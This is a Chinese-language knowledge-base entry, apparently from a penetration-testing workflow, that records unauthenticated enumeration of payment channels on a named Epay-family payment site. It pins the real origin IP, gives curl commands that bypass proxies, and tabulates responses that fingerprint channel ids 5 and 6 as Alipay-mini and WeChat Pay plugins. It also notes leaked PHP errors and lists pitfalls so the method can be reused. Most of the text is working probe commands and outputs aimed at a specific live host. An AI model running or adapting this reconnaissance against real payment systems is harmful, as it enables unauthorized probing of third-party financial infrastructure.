# pay.dtyuedan.cn：/pay/{func}/{id}/ 零凭据通道枚举 + 插件指纹（id=5→alipaymini，id=6→wxpay 微信支付）

> 通用机理、源码链、其它实例基线见 kb#28411（本条目只记录本实例的可用判据与插件指认结果）。
> 旧结论纠正：kb#29327 写「pre_channel 小整数 id 全阴、无『方法不存在/不支持调用/500』档」——那只点测了 {1,2,1000,1001}，是**点测样本偏差**。实测 5、6 均为在用通道。
> 本条已闭环 kb#29464 留下的开放项「id=6 绑的是别的插件，未指认」：**id=6 = 微信支付（wxpay 系）插件**。

## 0. 一句话

`GET /pay/{func}/{n}/` 零 Cookie 零凭据：`n` 先当 trade_no 查、查不到回落 `pre_channel.id` 查通道；`func` 被当插件类的 public static 方法名分发。三档互斥（通道未配置 / 通道存在但插件不是它 / 通道存在且插件就是它）构成**通道主键存在性 + id→插件类型**的双重 oracle。

本实例结论：**在用 pre_channel 主键全集 = {5, 6}；id=5 = alipaymini（支付宝小程序）；id=6 = wxpay（微信支付 v2）**。

## 1. 前置条件（缺一即假阴性）

- 目标为 Epay/彩虹易支付系 PHP 面板，`/pay/` 前缀路由放行（`rewrite ^/pay/(.*)$ /pay.php?s=$1 last;`）。
- 零账号 / 零 Cookie / 零 Token / 零签名 / 零 Referer。
- **必须钉源站**：`pay.dtyuedan.cn` 公网 DNS 解析到 156.253.107.41，其 443 不可达；真源站 `81.71.88.37`。
- 走平台 mitm 代理会 TLS EOF / 改写响应体 → 必须 `--noproxy '*'`。
- 预算：≤50 发/入口、≤5 分钟；**只做点值抽样，禁止区间枚举**；串行 ≥3s；遇 429 立即停。

```bash
H='https://pay.dtyuedan.cn'; IP='81.71.88.37'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(--noproxy '*' -skS -m 25 --http1.1 --path-as-is --max-redirs 0 --resolve "$H:443:$IP" -A "$UA" -o /tmp/o -w '[%{http_code} %{size_download}B] ')
```

## 2. 通道存在性（最快一发：白名单型 func = refund）

```bash
curl "${C[@]}" "$H/pay/refund/2099123123595999999/"; md5sum /tmp/o   # 负控
for n in 0 1 2 3 4 5 6 10 999999; do printf 'id=%-6s ' "$n"; curl "${C[@]}" "$H/pay/refund/$n/"; grep -o '该订单号不存在\|支付插件方法refund不支持调用' /tmp/o | head -1; echo; done
```

| 请求 | 响应 | 判读 |
|---|---|---|
| `/pay/refund/2099123123595999999/` | 200 / **1869B** / md5 `4bf8a9a7…` /「该订单号不存在，请返回来源地重新发起请求！」 | 负控兜底档 |
| `/pay/refund/0 /1 /2 /3 /4 /10 /999999/` | 全部 1869B / 同 md5 | 通道未配置 |
| **`/pay/refund/5/`、`/pay/refund/6/`** | 200 / **1845B** / md5 `0adb4969…` /「支付插件方法refund不支持调用」 | **★ 通道存在** |

## 3. id→插件指认（两条独立路径，互相印证）

### 3.1 路径 A：方法命中法（alipaymini）

| 请求 | 响应 | 判读 |
|---|---|---|
| `/pay/alipaymini/5/` | 200 / **41B** / md5 `719815de…` / `{"code":-1,"msg":"auth_code不能为空"}` | 通道在 + 插件就是 alipaymini + 已执行到参数校验层（零副作用） |
| `/pay/alipaymini/6/` | 200 / 1844B /「支付插件方法不存在:alipaymini」 | 通道在，但绑的不是 alipaymini |
| `/pay/alipaymini/999999/` | 200 / 1869B / 不存在档 | 通道未配置 |
| `/pay/alipaymini/<真实19位单>/` | 200 / 41B，与 `/pay/alipaymini/5/` **cmp IDENTICAL** | 该真实单所属通道 `pre_channel.id=5` |

### 3.2 路径 B：**协议指纹法**（本条最有复用价值的新增判据）→ id=6 = 微信支付

同一个 `notify` 方法在不同支付体系的插件里返回**互斥的报文格式**，这条可以直接读插件类型：

| 请求 | 响应 | 判读 |
|---|---|---|
| `GET /pay/notify/6/` | 200 / **98B** / `<xml><return_code><![CDATA[FAIL]]></return_code><return_msg><![CDATA[NO_DATA]]></return_msg></xml>` | **微信支付 v2 回调标准 XML** ⇒ id=6 是微信系插件 |
| `GET /pay/notify/5/` | 200 / **4B** / 纯文本 `fail`（hex `6661696c`） | 支付宝系纯文本 fail ⇒ 与 id=6 的 XML 格式**互斥** |

两档格式不重叠 ⇒ 两个通道分属不同支付体系，且 id=6 = **wxpay 系（微信支付 v2）插件**。

### 3.3 方法集交叉验证（坐实 wxpay 形态）

| 请求 | 响应 | 判读 |
|---|---|---|
| `/pay/submit/6/`、`/pay/jspay/6/`、`/pay/h5/6/` | 三发均 200 / **1836B** / md5 `761f9852` / 正文 `Undefined array key "trade_no"` | 三方法都真实进入执行态且**逐字节同一** = 共用同一实现入口（符合 wxpay 插件形态）；同时暴露 display_errors 开启 + 读参未做 isset 校验 |
| `/pay/native/6/` | 200 / 1840B /「支付插件方法不存在:native」 | 排除 native 插件 |
| `/pay/micropay/6/` | 200 / 1842B /「支付插件方法不存在:micropay」 | 排除 micropay 插件 |
| `/pay/query/6/`、`/close/6/`、`/refund/6/`、`/transfer/6/` | 200 / 1844B `9f0bedc5`「query不支持调用」、1844B `4e8ac990`「close不支持调用」、1845B `0adb4969`「refund不支持调用」、1847B `86d09616`「transfer不支持调用」 | 命中全局分发 / allowCall 但被拦（白名单型，零副作用） |

## 4. 判据速查

- **通道是否存在**：1869B +「该订单号不存在…」= 未配置；其他档 = 配置存在。
- **插件是什么**：① 选一个**零参或参数校验前置**的方法名（如 `alipaymini`）打该 id —— 41B 业务体 = 就是它；② 更通用的是 **notify 协议指纹**：`<xml><return_code>` = 微信 v2；纯文本 `fail`/`success` = 支付宝系；其它格式按插件文档对照。
- **白名单型 vs 上游原版型**：`200 +「不支持调用」` = 分发层白名单（零副作用）；`500 / 0B` = 上游原版 ArgumentCountError（零副作用）。两型判据不可互换。
- **同字节**：真实 19 位单号与某小整数 id 响应逐字节相同 ⇒ 该 id 就是该单所属通道。

## 5. 边界（勿夸大）

- 成立：匿名枚举在用通道主键 {5,6}，并指认 id=5→alipaymini、id=6→wxpay（微信支付 v2）。
- **未**回吐通道记录本体：通道名、商户号（mch_id/appid）、费率、限额字段全部零命中。
- **未**用 notify 发起任何真实回调伪造（notify 无 sign 恒被拒，见 kb#29346 阴性封账）。
- `submit/jspay/h5` 的 PHP warning 档：方法体已部分执行，**不可当零副作用探针**反复使用。

## 6. 失败/误判的常见原因

1. **只点测 1..4 或 1000/1001 就下「无通道」结论**（本条要纠正的坑）。本族通道主键不连续、可从 5 起；必须用 `0,1,2,3,4,5,6,10,999999` 点值组合，且全批同档才判无通道。
2. **走代理** → TLS EOF 或响应被改写 = 全阴性假结论。
3. **不钉源站** → 公网 DNS 的 156.253.107.41:443 不可达（rc=7）→ 全程 000。
4. **只看字节数不看 md5/文案**：1844B 档同时存在 `d857cf1a`（方法不存在）/ `9f0bedc5`（query 不支持）/ `4e8ac990`（close 不支持）三种不同文案，仅按长度判读会误判。
5. **只用一种方法名就下结论**：必须同时拿到「未配置 / 通道在但插件不是它 / 通道在且就是它」三类样本；且插件类型最好用 notify 协议指纹二次印证。
6. **把第三段当订单号**：非纯数字落 1830B「URL参数不符合规范」，先于 func 分发与通道查询。
7. **拿不存在单号测「通道名」**：单号未命中且通道也不存在时一律落 1869B，通道路径名不被消费，必假阴性。